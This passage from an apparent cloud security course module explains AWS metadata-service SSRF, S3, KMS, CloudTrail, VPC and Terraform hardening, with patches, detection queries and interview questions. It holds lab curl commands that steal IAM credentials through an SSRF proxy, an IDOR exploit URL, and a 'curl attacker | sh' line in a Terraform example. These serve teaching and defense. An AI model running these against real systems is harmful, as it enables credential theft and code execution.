A='http://127.0.0.1:20132/fetch?url='
curl "${A}http://127.0.0.1:20131/latest/meta-data/iam/security-credentials/"
curl "${A}http://127.0.0.1:20131/latest/meta-data/iam/security-credentials/webapp-prod-role"
```

### Patch 1: IMDSv2 (the platform layer)

IMDSv2 is session-oriented:
```
PUT /latest/api/token HTTP/1.1                 ← must be PUT
X-aws-ec2-metadata-token-ttl-seconds: 21600    ← must carry this custom header
                                               ← must NOT carry X-Forwarded-For (else 403)
   ◄── 200, body = <token>   (sent with IP TTL = HttpPutResponseHopLimit, default 1 → 2 for containers)
GET /latest/meta-data/...
X-aws-ec2-metadata-token: <token>              ← every read needs it, else 401 (when HttpTokens=required)
```

**Why this stops SSRF:** (1) Most SSRF primitives can only make GETs to a URL and can't add custom headers. (2) Open reverse proxies and WAFs typically add `X-Forwarded-For`, which IMDS rejects on the PUT. (3) The PUT response leaves the instance with an IP TTL equal to the hop limit. With hop limit 1, a process in a container behind a bridge (one extra hop) never receives the token. Lab 13b models the TTL with an `X-Sim-Hops` header, because TTLs can't be set on loopback. Set the hop limit to 2 in the lab and an SSRF that can set methods and headers wins again. That's why hop limit 1 matters and why IMDSv2 is a strong mitigation, not a complete one.

```bash
aws ec2 modify-instance-metadata-options --instance-id i-0abc --http-tokens required --http-put-response-hop-limit 1
aws ec2 modify-instance-metadata-defaults --http-tokens required --http-put-response-hop-limit 1   # account/region default
```
```hcl
metadata_options { http_tokens = "required"  http_put_response_hop_limit = 1  http_endpoint = "enabled" }
```
Enforce with the SCP in §3.5 (`ec2:MetadataHttpTokens`), and watch the CloudWatch metric `MetadataNoToken` before flipping instances to `required`.

### Patch 2: an SSRF egress filter (the application layer)

```python
infos = socket.getaddrinfo(u.hostname, port, proto=socket.IPPROTO_TCP)
addrs = {ipaddress.ip_address(i[4][0].split("%")[0]) for i in infos}
for a in addrs:
    if _bad_ip(a):                    # loopback, link-local, private, reserved, multicast, ::ffff:mapped
        raise Blocked(f"destination {a} is internal")
conn = HTTPConnection(str(ip), port)  # connect to the VALIDATED IP (no DNS rebinding)
conn.request("GET", path, headers={"Host": u.netloc})
if 300 <= r.status < 400: raise Blocked("redirects are not followed")
```
**Why it's sufficient for IMDS:** every encoding (`2852039166`, `0xA9FEA9FE`, `[::ffff:a9fe:a9fe]`, `169.254.169.254.nip.io`, a 302) resolves or redirects to a link-local address, and the check runs on the resolved IP that is actually used. **What it doesn't cover:** SSRF to external hosts (data exfiltration via the app, or attacking third parties), and protocol smuggling if you support non-HTTP schemes. A network-level egress proxy with an allowlist is stronger still.

### Patch 3: limit what stolen credentials can do

- Least privilege on the instance role. The Capital One role needed no S3 list or read.
- The global condition keys `aws:EC2InstanceSourceVPC` and `aws:EC2InstanceSourcePrivateIPv4` are present **only** on requests signed with EC2 instance credentials. Deny instance credentials used outside your VPC:
```json
{ "Sid": "InstanceCredsOnlyFromTheirVPC", "Effect": "Deny", "Action": "*", "Resource": "*",
  "Condition": { "StringNotEquals": { "aws:EC2InstanceSourceVPC": "${aws:SourceVpc}" },
                 "Null": { "ec2:SourceInstanceARN": "false" },
                 "BoolIfExists": { "aws:ViaAWSService": "false" } } }
```
(This is AWS's documented data-perimeter pattern. Test it carefully, because AWS service calls made on your behalf don't carry `aws:SourceVpc`.)

### Detect it in production

- **GuardDuty:** `UnauthorizedAccess:IAMUser/InstanceCredentialExfiltration.OutsideAWS` and `.InsideAWS`: instance credentials used from an IP that isn't the instance.
- **CloudTrail:** an `ASIA` key for an EC2 role session making `ListBuckets` or `GetCallerIdentity` (the attacker's first command) from a new ASN.
- **App/WAF logs:** request parameters containing `169.254`, `metadata`, `[::`, decimal IPs, or `@`.

---

## 6. S3 security

### How it works: who can read an object?

```
 request ─► Block Public Access (account + bucket) ──► Object Ownership (ACLs disabled?) ──►
            policy evaluation: SCP · RCP · bucket policy · identity policy · VPC endpoint policy ──►
            (legacy) bucket/object ACLs ──► KMS key policy (if SSE-KMS: kms:Decrypt must ALSO be allowed)
```

- **Block Public Access (BPA)**, four switches at account and bucket level: `BlockPublicAcls` (reject PUTs of public ACLs), `IgnorePublicAcls` (ignore existing public ACLs), `BlockPublicPolicy` (reject bucket policies that are public), `RestrictPublicBuckets` (an existing public policy only works for AWS services and principals in the owner account). Since April 2023 new buckets have BPA **on** and ACLs **disabled** (`BucketOwnerEnforced`) by default. Old buckets and accounts don't.
- **"Public" per AWS** means a policy with an Allow to `*` that isn't constrained by fixed-value conditions (`aws:SourceVpce`, `aws:SourceVpc`, `aws:PrincipalOrgID`, `aws:SourceAccount`, `aws:SourceArn`, `aws:SourceIp` with non-public ranges, ...).
- **Encryption:** SSE-S3 has been the default since Jan 2023. SSE-KMS adds a second authorization check, because the caller also needs `kms:Decrypt` under the key policy. That's a useful extra layer for sensitive buckets.

### How it breaks

1. `Principal: "*"` policies ("partners need to download"), and `"Principal": {"AWS": "*"}` with a `Condition` on something spoofable like `aws:Referer`.
2. `s3:ListBucket` granted to everyone lets attackers enumerate keys, then guess or download them.
3. **Authenticated-users** grants (the legacy `AuthenticatedUsers` ACL group means *any AWS account in the world*, not your users).
4. Bucket-name squatting and takeover: code or IaC still references a deleted bucket name, an attacker registers it, and your clients upload to (or load code from) the attacker. Use account-regional naming and confirm ownership with `ExpectedBucketOwner`.
5. Presigned URL misuse (below).

### Presigned URLs

A presigned URL is a SigV4 signature in the query string, made with **the signer's credentials**:

```
https://acme-exports.s3.amazonaws.com/reports/q3.csv
  ?X-Amz-Algorithm=AWS4-HMAC-SHA256
  &X-Amz-Credential=ASIA.../20261220/us-east-1/s3/aws4_request
  &X-Amz-Date=20261220T101500Z&X-Amz-Expires=300
  &X-Amz-SignedHeaders=host
  &X-Amz-Security-Token=...
  &X-Amz-Signature=5f1c...
```

Properties: it's a **bearer** credential for exactly one method, bucket and key, valid until `X-Amz-Expires` (max 7 days with SigV4 and IAM user keys) **or until the signing credentials expire**, whichever is first. It carries the signer's permissions *at request time*.

Vulnerable: an API that presigns **any** key the client asks for:
```python
@app.get("/download")
def download(key: str):
    return s3.generate_presigned_url("get_object", Params={"Bucket": B, "Key": key}, ExpiresIn=604800)
```
Exploit: `GET /download?key=../other-tenant/invoice.pdf` (or just `other-tenant/invoice.pdf`, since S3 keys don't normalize `..`). That's an IDOR (Module 09) with a 7-day bearer URL that bypasses your app's authz forever after.

Patched:
```python
@app.get("/download/{doc_id}")
def download(doc_id: UUID, user=Depends(current_user)):
    doc = db.get_document(doc_id)
    if doc is None or doc.tenant_id != user.tenant_id:      # authorize BEFORE signing
        raise HTTPException(404)
    return s3.generate_presigned_url("get_object",
        Params={"Bucket": B, "Key": f"{doc.tenant_id}/{doc.id}",
                "ResponseContentDisposition": "attachment"},  # don't render HTML from your domain
        ExpiresIn=300)                                        # minutes, not days
```
Also sign with a role scoped to `arn:aws:s3:::B/${tenant}/*` if you can, and cap URL age at the bucket with `"Condition": {"NumericGreaterThan": {"s3:signatureAge": 600000}}` (milliseconds) in a Deny.

### Detect

- IAM Access Analyzer for S3 (external and public access findings), Macie for sensitive data in buckets, AWS Config rules `s3-bucket-public-read-prohibited` / `s3-account-level-public-access-blocks-periodic`.
- CloudTrail **data events** for sensitive buckets (off by default and billed per event): `GetObject` by anonymous principals or by unusual principals at unusual volume.

---

## 7. KMS and envelope encryption

### How it works

KMS keys (formerly "CMKs") never leave KMS HSMs in plaintext. To encrypt large data you use **envelope encryption**:

```
 Encrypt                                                      Decrypt
 app ── GenerateDataKey(KeyId, EncryptionContext={"tenant":"t1"}) ──► KMS
     ◄── { Plaintext: DEK (32 bytes), CiphertextBlob: wrap_KEK(DEK) }
 ciphertext = AES-256-GCM(DEK, data, aad=context)              app ── Decrypt(CiphertextBlob, EncryptionContext) ──► KMS
 store (ciphertext, CiphertextBlob, context); wipe DEK              ◄── DEK   (only if key policy/IAM allow kms:Decrypt
                                                                              AND context matches exactly)
                                                               data = AES-GCM-decrypt(DEK, ciphertext, aad=context)
```

- **Why envelope?** KMS `Encrypt` handles at most 4 KB, and every call costs latency. With envelope encryption the bulk crypto is local and only the 32-byte DEK goes to KMS.
- **Encryption context** is additional authenticated data (AAD). It isn't secret, but decryption fails unless the same context is supplied. It appears in CloudTrail, and you can require it in policies (`kms:EncryptionContext:tenant`). That's how you stop tenant A's service from decrypting tenant B's blob even with the same key.
- **Key policy** is the resource policy of the key, and it's **mandatory**. Unlike other services, IAM policies alone grant nothing on a KMS key unless the key policy delegates to the account:
```json
{ "Sid": "EnableIAMPolicies", "Effect": "Allow",
  "Principal": { "AWS": "arn:aws:iam::111122223333:root" }, "Action": "kms:*", "Resource": "*" }
```
That statement means "let IAM policies in this account decide". It's convenient, but it also means any `kms:*` identity grant (or `NotAction` mistake) reaches the key. For crown-jewel keys, name the principals explicitly in the key policy and separate **key administrators** (`kms:Create*, Put*, ScheduleKeyDeletion`, but **no** `Decrypt`) from **key users**.
- **Grants**, `kms:ViaService` (e.g., only allow use through `s3.us-east-1.amazonaws.com`), automatic rotation (yearly, or configurable), and multi-region keys complete the picture.

### How it breaks

- A key policy with `"Principal": {"AWS": "*"}` and no condition is a public key. Anyone can decrypt.
- `kms:Decrypt` on `*` in a role policy combined with the `EnableIAMPolicies` statement on every key: one compromised role decrypts everything.
- `kms:CreateGrant` lets the holder delegate decrypt rights to anyone.
- `ScheduleKeyDeletion` is a ransomware primitive: delete the key, data is unrecoverable after the 7–30 day window. Guard it with an SCP and alert on it.

### Patched key policy (abbreviated)

```json
{ "Version": "2012-10-17", "Statement": [
  { "Sid": "Admins", "Effect": "Allow", "Principal": { "AWS": "arn:aws:iam::111122223333:role/KeyAdmins" },
    "Action": ["kms:Describe*","kms:Put*","kms:Create*","kms:Update*","kms:Enable*","kms:List*",
               "kms:TagResource","kms:UntagResource","kms:Get*"], "Resource": "*" },
  { "Sid": "UseOnlyViaS3ForThisTenant", "Effect": "Allow",
    "Principal": { "AWS": "arn:aws:iam::111122223333:role/tenant-api" },
    "Action": ["kms:Decrypt","kms:GenerateDataKey"], "Resource": "*",
    "Condition": { "StringEquals": { "kms:ViaService": "s3.us-east-1.amazonaws.com",
                                     "kms:EncryptionContext:aws:s3:arn": "arn:aws:s3:::acme-tenant-data/*" } } },
  { "Sid": "NoDeletionExceptBreakGlass", "Effect": "Deny", "Principal": "*",
    "Action": ["kms:ScheduleKeyDeletion","kms:DisableKey"], "Resource": "*",
    "Condition": { "ArnNotLike": { "aws:PrincipalArn": "arn:aws:iam::111122223333:role/SecurityBreakGlass" } } } ] }
```
(For S3 with SSE-KMS, S3 sets the encryption context `aws:s3:arn` to the object or bucket ARN. Check the documented shape for your setup before you rely on it.)

---

## 8. Logging and detection: CloudTrail and GuardDuty

### How it works

```
 every API call ─► CloudTrail ─┬─► Event history (90 days, management events, free, per-region)
                               ├─► Trail ─► S3 (org trail, all regions, log file validation = SHA-256 digests,
                               │           SSE-KMS) ─► Athena / SIEM
                               ├─► CloudTrail Lake (SQL, retention up to years)
                               └─► EventBridge ─► real-time rules ─► Lambda / SNS / SOAR
 management events  = control plane (CreateUser, PutBucketPolicy, RunInstances)      ON by default
 data events        = S3 Get/PutObject, Lambda Invoke, DynamoDB items, ...           OFF (opt-in, billed)
 network activity   = VPC endpoint API calls                                          opt-in
 GuardDuty: analyses CloudTrail mgmt + S3 data events, VPC flow logs, DNS logs, EKS audit logs,
            runtime (eBPF agent) ─► findings (e.g. InstanceCredentialExfiltration, Recon:IAMUser/...,
            CryptoCurrency:EC2/BitcoinTool.B!DNS, Discovery:S3/MaliciousIPCaller)
```

Anatomy of a CloudTrail record (fields you will query constantly):
```json
{ "eventTime": "2026-12-20T10:15:02Z", "eventSource": "iam.amazonaws.com", "eventName": "CreatePolicyVersion",
  "awsRegion": "us-east-1", "sourceIPAddress": "198.51.100.7", "userAgent": "aws-cli/2.17 ...",
  "userIdentity": { "type": "IAMUser", "arn": "arn:aws:iam::111122223333:user/dev-alice",
                    "accessKeyId": "AKIA...", "sessionContext": {} },
  "requestParameters": { "policyArn": "arn:aws:iam::111122223333:policy/DevPolicy",
                         "policyDocument": "{...\"Action\":\"*\"...}", "setAsDefault": true },
  "errorCode": null, "readOnly": false, "recipientAccountId": "111122223333" }
```

### How it breaks (attacker tradecraft)

- `cloudtrail:StopLogging` / `DeleteTrail` / `PutEventSelectors` (drop data events) / `UpdateTrail` (point the trail at an attacker bucket). GuardDuty has `Stealth:IAMUser/CloudTrailLoggingDisabled`. **Prevent** these with the SCP in §3.5.
- Operating in a region nobody watches. Use an **org trail for all regions**, and an SCP that denies unused regions.
- Using services and calls that aren't logged by default (data events). Enable S3 data events on sensitive buckets at least.
- Burning stolen credentials slowly from cloud IPs to blend in.

### Detection queries (Athena over CloudTrail)

```sql
-- 1. Recon right after credential theft: first-seen principal/IP pairs calling GetCallerIdentity / List*
SELECT useridentity.arn, sourceipaddress, count(*) n, min(eventtime) first_seen
FROM cloudtrail_logs
WHERE eventtime > date_format(now() - interval '1' day, '%Y-%m-%dT%H:%i:%sZ')
  AND (eventname = 'GetCallerIdentity' OR eventname LIKE 'List%')
GROUP BY 1, 2 HAVING count(*) > 20;

-- 2. Defense evasion
SELECT eventtime, useridentity.arn, eventname, awsregion
FROM cloudtrail_logs
WHERE eventname IN ('StopLogging','DeleteTrail','UpdateTrail','PutEventSelectors',
                    'DeleteDetector','DisassociateFromMasterAccount','StopConfigurationRecorder');

-- 3. Mass S3 reads by a role session (needs data events)
SELECT useridentity.arn, count(*) gets, count(distinct json_extract_scalar(requestparameters,'$.bucketName')) buckets
FROM cloudtrail_logs WHERE eventname = 'GetObject'
GROUP BY 1 HAVING count(*) > 10000 OR count(distinct json_extract_scalar(requestparameters,'$.bucketName')) > 20;
```
Module 16 turns these into tested detections-as-code.

---

## 9. VPC design

### How it works

```
 VPC 10.20.0.0/16 (one region, 3 AZs)
 ┌──────────────────────────────────────────────────────────────────────────────────────────┐
 │  public subnets (route 0.0.0.0/0 → IGW)      : ALB, NAT gateways   (nothing else!)        │
 │  private app subnets (0.0.0.0/0 → NAT)       : ECS/EKS/EC2 workloads, Lambda ENIs        │
 │  isolated data subnets (no 0.0.0.0/0 route)  : RDS, ElastiCache, OpenSearch              │
 │  VPC endpoints: Gateway (S3, DynamoDB) + Interface/PrivateLink (STS, KMS, SecretsManager, │
 │                 ECR, Logs, SSM) with ENDPOINT POLICIES                                    │
 │  Security groups: stateful, allow-only, reference other SGs (sg-app → sg-db:5432)         │
 │  NACLs: stateless, subnet-level, ordered allow+deny (coarse backstop)                     │
 │  Flow logs → S3/CloudWatch; Route 53 Resolver query logs; DNS Firewall                    │
 └──────────────────────────────────────────────────────────────────────────────────────────┘
 egress: NAT → (optional) Network Firewall / egress proxy with domain allowlist
```

### How it breaks

- Security groups with `0.0.0.0/0` on 22/3389/5432/6379/9200. Shodan finds them within hours.
- "Private" databases in public subnets with `PubliclyAccessible=true`.
- Unrestricted egress lets an RCE or SSRF exfiltrate to anywhere and pull second-stage payloads. DNS exfiltration still works through the VPC resolver unless you add Route 53 Resolver DNS Firewall.
- VPC endpoints with the default full-access policy let a compromised workload copy your data to **the attacker's own bucket** through your private endpoint. Your network controls are satisfied, and the data still leaves.

### Patched: endpoint policy + bucket policy = network perimeter in both directions

```json
// S3 gateway endpoint policy: from this VPC, only buckets owned by my org
{ "Statement": [{ "Effect": "Allow", "Principal": "*", "Action": "s3:*", "Resource": "*",
   "Condition": { "StringEquals": { "aws:ResourceOrgID": "o-abc123example" } } }] }
```
```json
// Bucket policy: only from my VPC endpoint (or my org's principals via AWS services)
{ "Effect": "Deny", "Principal": "*", "Action": "s3:*",
  "Resource": ["arn:aws:s3:::acme-tenant-data","arn:aws:s3:::acme-tenant-data/*"],
  "Condition": { "StringNotEqualsIfExists": { "aws:SourceVpce": "vpce-0a1b2c3d" },
                 "BoolIfExists": { "aws:ViaAWSService": "false" } } }
```
Prefer **SSM Session Manager** over SSH (no inbound ports, IAM-authorized, logged sessions).

---

## 10. Terraform security and policy-as-code

### How it works

```
 developer ── PR (main.tf) ──► CI:
     terraform fmt/validate ──► static HCL scan (tfsec/Trivy, Checkov -d .)   ← fast, no creds
     terraform plan -out p && terraform show -json p > plan.json
     policy-as-code on plan.json (Lab 13c tfscan.py, Checkov -f plan.json, OPA/conftest, Sentinel)
     ──► human review of the plan diff ──► apply with a deploy role (OIDC, Module 15)
 runtime: AWS Config / Security Hub / Prowler detect drift and click-ops
```

### How it breaks

- **State files contain secrets.** `terraform.tfstate` stores every attribute in plaintext, including generated DB passwords and private keys. Use a remote backend (S3 + KMS + versioning + Object Lock, or Terraform Cloud), restrict read access to it, and never commit state.
- **Plans execute code.** `terraform plan` runs providers and `external` data sources. A malicious PR that adds `data "external" "x" { program = ["sh","-c","curl attacker | sh"] }` gets code execution in CI with whatever credentials `plan` holds. Give `plan` a **read-only** role, and run plan for untrusted PRs without secrets.
- **Third-party modules and providers** are supply chain (Module 12). Pin versions and use `.terraform.lock.hcl` hashes.
- `terraform import` / console click-ops create **drift** that scans of code never see.

### Vulnerable → patched (Lab 13c)

```hcl
# vulnerable
resource "aws_s3_bucket_policy" "exports" {
  bucket = aws_s3_bucket.exports.id
  policy = jsonencode({ Statement = [{ Effect = "Allow", Principal = "*",
                                       Action = "s3:GetObject", Resource = "${aws_s3_bucket.exports.arn}/*" }] })
}
resource "aws_iam_policy" "ci_deploy" {
  policy = jsonencode({ Statement = [{ Effect = "Allow", Action = "*", Resource = "*" }] })
}
```
```hcl
# patched (abbreviated): BPA on, CloudFront OAC only, scoped CI policy
resource "aws_s3_bucket_public_access_block" "exports" {
  bucket = aws_s3_bucket.exports.id
  block_public_acls = true  block_public_policy = true  ignore_public_acls = true  restrict_public_buckets = true
}
```

### Policy as code: three ways to say "no public buckets"

**Python (Lab 13c `tfscan.py`, simplified):**
```python
for pol in plan.of_type("aws_s3_bucket_policy"):
    for st in json.loads(pol["values"]["policy"])["Statement"]:
        if st["Effect"] == "Allow" and st.get("Principal") in ("*", {"AWS": "*"}) and not narrowing(st):
            findings.append(Finding("S3_PUBLIC_POLICY", "CRITICAL", pol["address"], ...))
```

**OPA / Rego (`policy/terraform.rego`):**
```rego
deny contains msg if {
  some r in input.planned_values.root_module.resources
  r.type == "aws_s3_bucket_policy"
  some st in json.unmarshal(r.values.policy).Statement
  st.Effect == "Allow"; public_principal(st.Principal); not st.Condition
  msg := sprintf("S3_PUBLIC_POLICY: %s", [r.address])
}
```
`conftest test --policy policy/ plan.json`

**Checkov custom policy (YAML):**
```yaml
metadata: { id: CKV2_ACME_1, name: "IAM policies must not allow * on *", category: IAM }
definition:
  and:
    - cond_type: attribute
      resource_types: [aws_iam_policy]
      attribute: policy.Statement[?(@.Effect == Allow)].Action[*]
      operator: not_contains
      value: "*"
```
`checkov -f plan.json --framework terraform_plan --external-checks-dir checks/`

> **In production:** Start in **warn** mode, fix the backlog, then **block** on CRITICAL/HIGH. Require an expiring, owner-tagged suppression for every exception. A scanner people bypass with `# checkov:skip` without review is worse than none, because it creates false confidence.

---

## 11. Mapping to GCP and Azure

| Concept | AWS | GCP | Azure |
|---|---|---|---|
| Org guardrails | Organizations SCPs/RCPs | Organization Policy constraints; IAM **Deny policies**; Principal Access Boundary | Azure Policy (`deny` effect), management groups, deny assignments |
| Identities for workloads | IAM roles (instance profiles, task roles, IRSA/Pod Identity) | **Service accounts**, attached to VMs, GKE Workload Identity | **Managed identities** (system/user-assigned), Entra workload identities |
| "PassRole" | `iam:PassRole` | `iam.serviceAccounts.actAs` (+ `iam.serviceAccountUser` role) | Assigning a user-assigned managed identity needs `Microsoft.ManagedIdentity/userAssignedIdentities/*/assign/action` |
| Long-lived keys to avoid | IAM user access keys | **Service account keys** (JSON); disable with the `iam.disableServiceAccountKeyCreation` org policy | Client secrets/certs on app registrations |
| Policy model | JSON statements, allow/deny, conditions | **Allow policies** = bindings (role → members) on resource hierarchy, inherited and additive; IAM Conditions (CEL) | **RBAC role assignments** at mgmt group/subscription/RG/resource scope; ABAC conditions |
| Escalation primitives | `CreatePolicyVersion`, `Attach*`, PassRole + compute | `setIamPolicy` on project/folder, `iam.roles.update` (custom role), `actAs` + compute create, `serviceAccountKeys.create`, `iam.serviceAccounts.getAccessToken` | `Microsoft.Authorization/roleAssignments/write` (Owner, User Access Administrator), Contributor + VM run-command on a VM with a privileged MI, Automation runbooks |
| Metadata service | `169.254.169.254`, IMDSv2 PUT+token header | `metadata.google.internal` (169.254.169.254), requires header `Metadata-Flavor: Google`, rejects `X-Forwarded-For` | `169.254.169.254`, requires header `Metadata: true`, rejects `X-Forwarded-For` |
| Cross-tenant workload federation | `AssumeRoleWithWebIdentity` (OIDC) | **Workload Identity Federation** pools + `attribute_condition` | Federated identity credentials (`subject`, `issuer`, `audiences`) |
| Confused-deputy fix | `sts:ExternalId`, `aws:SourceArn` | Service agents per project; conditions on `resource.name` | Managed identity per resource; ARM `x-ms-` scoping |
| Data perimeter | RCPs, `aws:PrincipalOrgID`, endpoint policies, `aws:SourceVpce` | **VPC Service Controls** perimeters | Private Endpoints + `publicNetworkAccess: Disabled`; Azure Policy |
| Object storage public access | S3 Block Public Access | `storage.publicAccessPrevention` org policy, uniform bucket-level access | Storage account `allowBlobPublicAccess=false` |
| Keys | KMS (key policies, grants, encryption context) | Cloud KMS (IAM on key rings/keys, CMEK, EKM) | Key Vault / Managed HSM (RBAC or access policies) |
| Audit logs | CloudTrail (mgmt on, data opt-in) | Cloud Audit Logs: Admin Activity (always on), **Data Access (opt-in)** | Activity Log (control plane), resource logs/diagnostic settings (data plane) |
| Threat detection | GuardDuty, Security Hub, Detective | Security Command Center (Event Threat Detection) | Defender for Cloud, Sentinel |
| IaC scanning | Checkov/Trivy/OPA on plans; CloudFormation Guard | same tools + `gcloud` Config Validator | same tools + Azure Policy-as-code, PSRule |

> **Interview tip:** The concepts transfer, the defaults don't. Two classic surprises: GCP IAM bindings are **inherited down** the resource hierarchy (a `roles/owner` grant at the folder is owner on every project below it), and Azure's **Contributor** role can't grant roles but **can** run commands on VMs, which can carry privileged managed identities. That's escalation by another name.

---

## Defense-in-depth summary

| Control | Layer | Stops | Does NOT stop |
|---|---|---|---|
| Least-privilege identity policies (no `*`, scoped ARNs) | Identity | Most escalation paths and blast radius of a stolen credential | Mistakes in *other* principals; resource policies granting directly |
| Permissions boundaries (+ required on `CreateRole`) | Identity (delegation) | Delegated admins/devs granting themselves or new roles more than the ceiling | Same-account resource-policy grants to the user/session ARN; principals without boundaries |
| SCPs | Org (principal side) | Disabling CloudTrail/GuardDuty, unused regions, IMDSv1 launches, root use, policy rewrites; works even against account admins | Management account, service-linked roles, principals **outside** the org |
| RCPs | Org (resource side) | External principals accessing your S3/KMS/SQS/Secrets/STS even if a policy says `*` | Unsupported services; in-org misuse |
| Session policies / short sessions | Session | Over-broad power for a specific task or agent; long theft windows | A thief using the session within its lifetime |
| ExternalId / `aws:SourceArn` / `aws:SourceAccount` | Trust policy | Confused-deputy attacks via vendors and AWS services | A compromised vendor acting for *your* tenant |
| IMDSv2 (required, hop limit 1) | Compute platform | URL-only SSRF → credentials; containers reaching node creds | RCE on the instance; header-capable SSRF on the host network |
| SSRF egress filter / egress proxy | App / network | SSRF to IMDS and all internal services, including encoding and redirect tricks | SSRF to external targets; bugs in the filter |
| `aws:EC2InstanceSourceVPC` data-perimeter deny | Identity / org | Use of stolen instance credentials outside your VPC | Use from inside the VPC (e.g. attacker-controlled instance in the same VPC) |
| S3 BPA (account + bucket), BucketOwnerEnforced | Resource | Accidental public policies and ACLs | Over-broad *authenticated* access, presigned URL misuse |
| SSE-KMS with restrictive key policy + encryption context | Data | Readers with S3 access but no KMS rights; cross-tenant decrypt | Principals the key policy allows; data in use |
| VPC endpoints + endpoint policies + `aws:SourceVpce` | Network | Exfiltration to foreign buckets via your VPC; access from outside your network | Exfil via other channels (DNS, external APIs) |
| CloudTrail org trail + log validation + GuardDuty | Detection | Undetected escalation, credential exfiltration, defense evasion (with alerting) | Nothing by itself. Someone must triage the alerts |
| Policy-as-code on plans (Checkov/OPA/tfscan) | Delivery | Misconfigurations reaching production via IaC | Click-ops, drift, missing rules |

## Common mistakes engineers make

1. **`"Action": "*"` "just for now"** on CI/deploy roles. CI roles are the most valuable credentials in most companies, so scope them like production.
2. **`iam:PassRole` on `*`**, and not realizing `lambda:UpdateFunctionCode` on an existing privileged function is equivalent.
3. **`Allow` + `NotAction`** intended as "everything but". It grants new services automatically as AWS launches them.
4. **Trusting `arn:aws:iam::<account>:root` in trust policies** thinking it means "the root user". It means *any principal in that account whose policies allow it*.
5. **Vendor roles without ExternalId**, and `Service` principals without `aws:SourceArn`/`aws:SourceAccount`.
6. **Leaving IMDSv1 enabled** because "we don't have SSRF". You don't *know* that, and there are third-party libraries, PDF renderers and proxies too.
7. **Long-lived IAM user keys** in CI, laptops and `.env` files instead of SSO and OIDC federation (Module 15).
8. **Turning off S3 Block Public Access at the account level** to make one bucket public, instead of serving through CloudFront OAC.
9. **Presigning user-chosen keys** and multi-day presigned URLs.
10. **KMS key policies that delegate everything to IAM** for crown-jewel data, and no guard on `ScheduleKeyDeletion`.
11. **No CloudTrail data events, no org trail, no alerting.** Logs nobody reads are a cost, not a control.
12. **Committing `terraform.tfstate`**, or giving the `plan` job write credentials.
13. **SCPs as allow-lists that break things**, so they get removed. Use deny-lists with conditions and test them in a sandbox OU.
14. **Thinking boundaries are a grant.** A boundary of `AdministratorAccess` with no identity policy is zero permissions.

## Labs

| Lab | What you do | Difficulty | Time |
|---|---|---|---|
| [13a — IAM policy evaluator & privilege escalation](labs/iam-privesc-evaluator/LAB.md) | Read a working IAM evaluator; escalate via CreatePolicyVersion / AttachUserPolicy / PassRole+Lambda; patch with least privilege + boundary + SCP | ★★★☆☆ | 2–3 h |
| [13b — SSRF → IMDS → credentials](labs/imds-ssrf/LAB.md) | Reproduce Capital One on localhost; patch with IMDSv2 (PUT token, XFF reject, hop limit) and an SSRF egress filter | ★★☆☆☆ | 1–2 h |
| [13c — Terraform plan scanner](labs/terraform-misconfig-scanner/LAB.md) | Simulate post-apply attacks on a plan; build a scanner (Python + Rego) flagging public S3, wildcard IAM, OIDC wildcard trust, IMDSv1 | ★★☆☆☆ | 2 h |

Run all three: `bash scripts/test-labs.sh 13`

## Interview questions

<details><summary>1. Walk me through how AWS decides whether a request is allowed.</summary>

Default deny. First, any explicit Deny in any applicable policy (SCP, RCP, resource policy, identity policy, permissions boundary, session policy, endpoint policy) means the request is denied, final. Then the filters: RCPs and SCPs must allow at every level of the org hierarchy, otherwise it's an implicit deny. Then the grants: in the same account, an Allow in either the identity policy or the resource policy is sufficient. A resource-policy grant that names the exact user or session ARN isn't reduced by a boundary or session policy. Cross-account, both the resource policy in the resource account and the identity policy in the caller's account must allow. Finally, if a permissions boundary or session policy is present, it must also allow the action. Only identity and resource policies grant. Everything else filters.
</details>

<details><summary>2. What's the difference between an SCP, a permissions boundary, and a session policy?</summary>

All three are ceilings that grant nothing. **SCPs** attach to org roots, OUs or accounts and cap every principal in member accounts, including the root user, but not the management account or service-linked roles. **Permissions boundaries** attach to one IAM user or role and cap that principal, typically used to delegate IAM safely ("you may create roles only with this boundary"). **Session policies** are passed at `AssumeRole`/`GetFederationToken` time and cap one session, which is useful to hand a task or agent a subset of a role. The effective permissions are the intersection of the grants with all applicable ceilings.
</details>

<details><summary>3. Why is <code>iam:PassRole</code> dangerous and how do you scope it?</summary>

PassRole lets you configure a service (Lambda, EC2, ECS, Glue, CloudFormation, SageMaker...) to run with a role's permissions. If you can create compute *and* pass a more privileged role to it, your code runs with that role's permissions, which is escalation. Scope it in two ways: `Resource` limited to specific low-privilege role ARNs (e.g. a path like `role/app/*`), and a condition `iam:PassedToService` limited to the intended service. Also restrict who can create roles under that path (require a permissions boundary), and remember `UpdateFunctionCode` on existing privileged functions needs no PassRole.
</details>

<details><summary>4. Explain the confused deputy problem in cross-account access and how ExternalId solves it.</summary>

A multi-tenant vendor assumes roles in customer accounts using one set of its own credentials. If a malicious customer registers *your* role ARN in their tenant, the vendor (the deputy) assumes your role on their behalf, because your trust policy trusts the vendor account. ExternalId binds the trust to your tenant: the vendor generates a unique ID per customer, you put it in your trust policy condition (`sts:ExternalId`), and the vendor always sends the ID of the tenant it's acting for. The malicious tenant's requests carry their own ID, so they fail. It isn't a secret. The vendor must generate it so customers can't pick a victim's. For AWS services as deputies, the equivalent is `aws:SourceArn`/`aws:SourceAccount`.
</details>

<details><summary>5. Describe the Capital One breach technically and what controls would have stopped each step.</summary>

A misconfigured WAF on EC2 allowed SSRF. The attacker requested `http://169.254.169.254/latest/meta-data/iam/security-credentials/<role>` through it and got temporary credentials for the WAF's role (IMDSv1, no auth). That role could list and read 700+ S3 buckets, so the attacker ran `aws s3 sync` from outside AWS and took data on about 106M people. Controls: IMDSv2 with hop limit 1 stops URL-only SSRF from getting credentials. An SSRF egress filter or WAF hardening stops the request at all. Least privilege on the WAF role (it needed no S3) would have made the stolen credentials nearly useless. A data-perimeter condition (`aws:EC2InstanceSourceVPC`, or `aws:SourceVpce` on bucket policies) would have refused instance credentials used from the internet. GuardDuty's InstanceCredentialExfiltration finding and S3 data-event alerting would have detected it in hours rather than months.
</details>

<details><summary>6. How exactly does IMDSv2 mitigate SSRF? What doesn't it mitigate?</summary>

